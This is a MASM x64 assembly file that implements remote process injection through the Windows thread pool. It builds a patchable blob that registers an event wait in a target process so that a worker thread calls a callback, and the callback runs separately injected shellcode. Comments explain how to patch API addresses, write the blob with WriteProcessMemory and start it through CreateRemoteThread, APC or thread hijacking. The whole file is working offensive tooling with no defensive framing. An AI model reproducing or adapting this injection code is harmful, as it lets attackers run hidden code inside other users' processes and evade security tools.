; Flow inside target process:
;   CreateEventW(NULL, FALSE, FALSE, NULL) -> hEvent
;   RtlRegisterWait(&hWait, hEvent, MyCallback, NULL, INFINITE, WT_EXECUTEONLYONCE)
;   SetEvent(hEvent) -> triggers the wait
;   Target thread pool (ntdll!TppWorkerThread) calls MyCallback
;   MyCallback jumps to the separate remote shellcode address
;   RtlDeregisterWaitEx(hWait, INVALID_HANDLE_VALUE) cleans up
;
; NOTE on Flat Blob:
;   All API calls use `mov rax, 3333333333333333h; call rax` placeholders.
;   Patch these 5 slots in your C loader before WriteProcessMemory:
;     1) CreateEventW
;     2) RtlRegisterWait
;     3) SetEvent
;     4) RtlDeregisterWaitEx
;     5) Remote shellcode address (in MyCallback)


OPTION CASEMAP:NONE

.code


; Entry point (called via CreateRemoteThread / APC / hijack)... you choice 

PUBLIC TP_RemoteWaitProxyInjection
TP_RemoteWaitProxyInjection PROC FRAME



    ; --- Prologue ---
    ; Save non-volatile registers used across API calls
    ; these will hold hanldes and rcx, rdx, r8 r9 values destory
    push rbx
    push r12
    push r13
    .pushreg rbx
    .pushreg r12
    .pushreg r13




    ; Stack layout (0x50 bytes):
    ;   [rsp+00h..1Fh] = 32-byte shadow space
    ;   [rsp+20h]      = 5th arg slot (Milliseconds)
    ;   [rsp+28h]      = 6th arg slot (Flags)
    ;   [rsp+30h]      = local hWait (8 bytes)
    ;   [rsp+38h..4Fh] = padding for 16-byte alignment
    sub rsp, 50h
    .allocstack 50h
    .endprolog




    ; hEvent = CreateEventW(NULL, FALSE, FALSE, NULL)
    ;   rcx = NULL, rdx = FALSE, r8 = FALSE, r9 = NULL
    xor ecx, ecx
    xor edx, edx
    xor r8d, r8d
    xor r9d, r9d
    mov rax, 3333333333333333h      ; [PATCH] CreateEventW
    call rax

    ; Preserve hEvent across subsequent calls
    mov rbx, rax




    ; RtlRegisterWait(&hWait, hEvent, MyCallback, NULL,
    ;                    INFINITE, WT_EXECUTEONLYONCE)
    ;   rcx = &hWait
    ;   rdx = hEvent
    ;   r8  = MyCallback
    ;   r9  = NULL (Context)
    ;   [rsp+20h] = INFINITE (0xFFFFFFFF, qword slot)
    ;   [rsp+28h] = WT_EXECUTEONLYONCE (8, qword slot)
    ;   Returns NTSTATUS in rax (0 = success)

    mov qword ptr [rsp+30h], 0      ; local hWait = NULL

    lea rcx, [rsp+30h]              ; PHANDLE NewWaitObject
    mov rdx, rbx                    ; HANDLE Object
    lea r8, MyCallback        ; Callback (MASM auto RIP-relative) - do not use explicit rip
    xor r9d, r9d                    ; Context = NULL

    mov qword ptr [rsp+20h], 0FFFFFFFFh ; Milliseconds = INFINITE
    mov qword ptr [rsp+28h], 8          ; Flags = WT_EXECUTEONLYONCE

    mov rax, 3333333333333333h      ; [PATCH] RtlRegisterWait
    call rax

    ; Save hWait in non-volatile r12
    mov r12, [rsp+30h]




    ; 3) SetEvent(hEvent)
    ;   Signals the event; thread pool queues MyCallback
    mov rcx, rbx
    mov rax, 3333333333333333h      ; [PATCH] SetEvent
    call rax


    ;  RtlDeregisterWaitEx(hWait, INVALID_HANDLE_VALUE)
    ;   rcx = hWait
    ;   rdx = INVALID_HANDLE_VALUE (-1) -> wait synchronously
    mov rcx, r12
    mov rdx, -1
    mov rax, 3333333333333333h      ; [PATCH] RtlDeregisterWaitEx
    call rax

    ; --- Epilogue & clean ---
    add rsp, 50h
    pop r13
    pop r12
    pop rbx
    ret



TP_RemoteWaitProxyInjection ENDP




; MyCallback - executed by the target's thread pool worker.
; Signature: void CALLBACK(PVOID Context, BOOLEAN TimerOrWaitFired)
;   rcx = Context (NULL)
;   rdx = TimerOrWaitFired
;
; This callback jumps to the separate shellcode buffer whose
; absolute address is patched into the 3333333333333333h slot.
MyCallback PROC FRAME
    push rbx
    .pushreg rbx
    sub rsp, 20h                    ; shadow space + 16-byte align
    .allocstack 20h
    .endprolog

    ; Load remote shellcode address and jump/call it
    mov rax, 3333333333333333h      ; [PATCH] shellcode address
    call rax                        ; execute shellcode; returns here

    add rsp, 20h
    pop rbx
    ret
MyCallback ENDP

END